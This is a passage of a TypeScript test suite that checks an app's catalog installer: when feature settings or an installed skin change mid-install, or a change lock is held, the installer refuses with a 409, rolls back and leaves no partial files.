    const pending = api.post("/os/api/catalog/templates/install", { id: "focus-desk", confirmed: true, confirmedCodeExecution: true, ...fx.pin("focus-desk") });
    // written down, the server waiting for its guard: a save made outside it, then the guard says it's watching
    let txn: any = null;
    for (const until = Date.now() + 90_000; Date.now() < until; await new Promise((r) => setTimeout(r, 20))) {
      txn = readTxn(data);
      if (txn?.state === "prepared") break;
    }
    assert.equal(txn?.state, "prepared", "the change was written down");
    writeFileSync(join(data, "features.json"), "{\"pages\":true}\n");
    writeFileSync(join(own, "guard.pid"), `${process.pid} ${txn.id}\n`);
    const r = await pending;
    assert.deepEqual([r.status, r.data.error, r.data.plain], [409, "Focus Desk wasn't installed. Your feature switches or chosen look changed while it was being checked, so nothing was changed. Look it over again and install it.", true]);
    assert.equal(readFileSync(join(data, "features.json"), "utf8"), "{\"pages\":true}\n", "the save stays");
    assert.ok(!existsSync(join(data, "active-skin.json")) && !existsSync(join(data, "skins", "midnight-slate")), "the look isn't put in or chosen");
    assert.deepEqual(tree(repo), code, "no add-on is put in");
    assert.equal(readTxn(data)!.state, "rolled_back", "the change is settled as put back");
    assert.ok(!changePending(data));
    assert.deepEqual(leftovers(repo, data), []);
  } finally {
    guardLock!();
    rmSync(join(own, "guard.pid"), { force: true });
  }
});

test("a look already installed that a setup reuses is hashed again right before the switch: changed while its add-on was checked, nothing is switched", async () => {
  const fx = fixture();
  const repo = fakeRepo();
  let reached!: () => void;
  const asked = new Promise<void>((r) => { reached = r; });
  let open!: () => void;
  const until = new Promise<void>((r) => { open = r; });
  const { box, api } = await osAt(repo, await catalogServer(fx.files, { path: "/addons/hello/server.ts", reached, until }), true);
  const data = join(box.dir, "data");
  const lookPin = { id: "midnight-slate", commit: COMMIT, sha256: fx.digests.slate };
  assert.equal((await api.post("/os/api/catalog/skins/install", lookPin)).status, 200);
  const plan = (await api.get("/os/api/catalog/templates/focus-desk/plan")).data.plan;
  assert.deepEqual([plan.pieces[0].kind, plan.pieces[0].status], ["skin", "activate"], "the installed look is reused as it is");
  const code = tree(repo);
  const switches = look(box).features;
  const pending = api.post("/os/api/catalog/templates/install", { id: "focus-desk", confirmed: true, confirmedCodeExecution: true, ...fx.pin("focus-desk") });
  await asked;
  writeFileSync(join(data, "skins", "midnight-slate", "skin.css"), ":root { --signal: #ef4444; }\n");
  open();
  const r = await pending;
  assert.deepEqual([r.status, r.data.error, r.data.plain], [409, "Focus Desk wasn't installed. The look it uses changed on your OS while it was being checked, so nothing was changed. Look it over again and install it.", true]);
  assertPlain(r.data.error);
  assert.ok(!existsSync(join(data, "active-skin.json")), "the changed look isn't chosen");
  assert.equal(look(box).features, switches, "nor the switches changed");
  assert.deepEqual(tree(repo), code, "nor an add-on put in");
  assert.ok(!changePending(data));
});

test("a save turned away answers at once, and a look install never downloads or tidies anything while a change holds the looks or one is pending", async () => {
  const fx = fixture();
  const repo = fakeRepo();
  let downloads = 0;
  const { box, api } = await osAt(repo, await catalogServer(fx.files, { path: "/skins/midnight-slate/skin.json", reached: () => { downloads++; }, until: Promise.resolve() }), false);
  const data = join(box.dir, "data");
  const BUSY = "Your OS is putting in or checking a change right now, like a setup from the catalog, an add-on or an update, so this wasn't saved. Try again in a minute.";
  const lookPin = { id: "midnight-slate", commit: COMMIT, sha256: fx.digests.slate };
  // an earlier look install's leftovers, more than an hour old
  const stale = join(data, "skins", ".bak-midnight-slate-0badf00d");
  mkdirSync(stale, { recursive: true, mode: 0o700 });
  writeFileSync(join(stale, "skin.json"), skinJson("Old"));
  const longAgo = new Date(Date.now() - 2 * 60 * 60 * 1000);
  utimesSync(stale, longAgo, longAgo);

  // the change lock held (an update or another change at work): turned away at once, nothing downloaded or tidied
  const release = takeChangeLock(repo);
  assert.ok(release);
  try {
    const t0 = Date.now();
    for (let i = 0; i < 10; i++) {
      const r = await api.put("/os/api/features", { pages: i % 2 === 0 });
      assert.deepEqual([r.status, r.data.error], [409, BUSY]);
    }
    const took = Date.now() - t0;
    assert.ok(took < 1_500, `ten saves turned away without waiting on the lock (took ${took} ms)`);
    const r = await api.post("/os/api/catalog/skins/install", lookPin);
    assert.deepEqual([r.status, r.data.error], [409, BUSY]);
  } finally {
    release!();
  }
  assert.deepEqual({ downloads, tidied: !existsSync(stale) }, { downloads: 0, tidied: false }, "nothing downloaded or tidied");

  // a change pending (a setup's, switched in and waiting on its check): the same
  const sw = templateSwitch(data);
  const txn = holding(sw.root, () => applyTxn(data, sw.root, prepareTxn(data, sw.spec())));
  const p = await api.post("/os/api/catalog/skins/install", lookPin);
  assert.deepEqual([p.status, p.data.error], [409, BUSY]);
  assert.deepEqual({ downloads, tidied: !existsSync(stale) }, { downloads: 0, tidied: false }, "nothing downloaded or tidied");
  // settled: the install goes through, and the old leftovers are tidied, inside the lock
  assert.equal(await superviseTxn(data, sw.root, fakeDeps(() => null).deps, txn.id), "rolled_back");
  const ok = await api.post("/os/api/catalog/skins/install", lookPin);
  assert.equal(ok.status, 200, JSON.stringify(ok.data));
  assert.ok(downloads > 0);
  assert.ok(!existsSync(stale), "tidied once the install holds the lock");
});
